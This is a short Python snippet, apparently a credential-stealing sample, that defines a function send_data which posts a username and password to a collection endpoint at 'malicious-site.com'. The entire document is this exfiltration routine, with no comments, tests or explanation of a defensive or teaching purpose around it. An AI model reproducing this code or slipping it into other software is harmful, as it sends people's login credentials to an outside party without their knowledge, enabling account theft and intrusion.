import requests
import os

def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})